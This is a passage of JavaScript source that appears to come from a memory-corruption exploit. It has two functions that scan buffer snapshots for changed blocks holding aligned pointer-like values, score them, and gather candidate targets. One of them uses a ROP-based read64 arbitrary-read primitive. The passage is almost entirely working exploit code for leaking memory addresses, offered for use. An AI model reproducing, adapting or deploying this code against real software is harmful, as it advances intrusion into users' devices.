 * the read64 path performs; the BigInt words are only rebuilt for a surviving candidate.
 * Exported so the host test can drive it over synthetic buffers.
 */
export function scanChangedBlocksWithWords(prevWords, curWords, effectiveEnd, config, roundInfo) {
    const blockSize = config.CONTROL_SIZE;
    let blockCount = 0;
    let changed = 0;
    let clCount = 0;
    const candidates = [];

    for (let off = blockSize; off + blockSize <= effectiveEnd; off += blockSize) {
        blockCount++;

        const base = off >>> 2;
        const prevLow = prevWords[base];
        const prevHigh = prevWords[base + 1];
        const curLow = curWords[base];
        const curHigh = curWords[base + 1];

        if (prevLow === curLow && prevHigh === curHigh) {
            continue;
        }

        changed++;

        let tailMatch = true;

        for (let t = 8; t < blockSize; t += 8) {
            const index = base + (t >>> 2);

            if (prevWords[index] !== curWords[index] ||
                prevWords[index + 1] !== curWords[index + 1]) {
                tailMatch = false;
                break;
            }
        }

        if (tailMatch) {
            clCount++;
        }

        /* Same shape tests as the read64 pass: 0x100000000 <= value < 0x8000000000. */
        const isPtr = curHigh >= 1 && curHigh < 0x80;
        const isAligned = isPtr && (curLow & 0x3FFF) === 0;
        const low24ok = isPtr && (curLow & 0xFFFFFF) !== 0;

        let zeroTail = false;
        let zeroAfter32 = false;

        if (isPtr && isAligned && low24ok) {
            zeroTail = true;

            for (let zt = 8; zt < 64; zt += 8) {
                const index = base + (zt >>> 2);

                if (curWords[index] !== 0 || curWords[index + 1] !== 0) {
                    zeroTail = false;
                    break;
                }
            }

            zeroAfter32 = true;

            for (let za = 32; za < blockSize; za += 8) {
                const index = base + (za >>> 2);

                if (curWords[index] !== 0 || curWords[index + 1] !== 0) {
                    zeroAfter32 = false;
                    break;
                }
            }
        }

        let strength = 0;

        if (tailMatch && isPtr && isAligned && low24ok) {
            strength = 3;
        } else if (isPtr && isAligned && low24ok && zeroTail) {
            strength = 2;
        } else if (isPtr && isAligned && low24ok && zeroAfter32) {
            strength = 1;
        }

        if (strength > 0) {
            candidates.push({
                offset: off, target: (BigInt(curHigh) << 32n) | BigInt(curLow),
                round: roundInfo.round,
                previous: (BigInt(prevHigh) << 32n) | BigInt(prevLow),
                neighbor: roundInfo.name, changedLink: tailMatch,
                zeroTail, zeroAfter32, strength
            });
        }
    }

    return {blockCount, changed, clCount, candidates};
}

/** The same block scan over the ROP read64 primitive, used when no words view qualified. */
function scanChangedBlocksWithRead64(bufPrev, bufCur, effectiveEnd, config, roundInfo) {
    let blockCount = 0;
    let changed = 0;
    let clCount = 0;
    const candidates = [];

    for (let off = config.CONTROL_SIZE;
        off + config.CONTROL_SIZE <= effectiveEnd;
        off += config.CONTROL_SIZE) {
        blockCount++;
        const prevHead = read64(bufPrev + BigInt(off));
        const curHead = read64(bufCur + BigInt(off));

        if (prevHead === curHead) {
            continue;
        }

        changed++;

        let tailMatch = true;

        for (let t = 8; t < config.CONTROL_SIZE; t += 8) {
            if (read64(bufPrev + BigInt(off + t)) !==
                read64(bufCur + BigInt(off + t))) {
                tailMatch = false;
                break;
            }
        }

        if (tailMatch) {
            clCount++;
        }

        const cBig = curHead;
        const isPtr = cBig >= 0x100000000n && cBig < (1n << 39n);
        const isAligned = isPtr && cBig % 0x4000n === 0n;
        const low24ok = isPtr && (cBig & 0xFFFFFFn) !== 0n;

        let zeroTail = false;
        let zeroAfter32 = false;

        if (isPtr && isAligned && low24ok) {
            zeroTail = true;
            for (let zt = 8; zt < 64; zt += 8) {
                if (read64(bufCur + BigInt(off + zt)) !== 0n) {
                    zeroTail = false;
                    break;
                }
            }
            zeroAfter32 = true;
            for (let za = 32; za < config.CONTROL_SIZE; za += 8) {
                if (read64(bufCur + BigInt(off + za)) !== 0n) {
                    zeroAfter32 = false;
                    break;
                }
            }
        }

        let strength = 0;

        if (tailMatch && isPtr && isAligned && low24ok) {
            strength = 3;
        } else if (isPtr && isAligned && low24ok && zeroTail) {
            strength = 2;
        } else if (isPtr && isAligned && low24ok && zeroAfter32) {
            strength = 1;
        }

        if (strength > 0) {
            candidates.push({
                offset: off, target: cBig, round: roundInfo.round,
                previous: prevHead,
                neighbor: roundInfo.name, changedLink: tailMatch,
                zeroTail, zeroAfter32, strength
            });
        }
    }

    return {blockCount, changed, clCount, candidates};
}
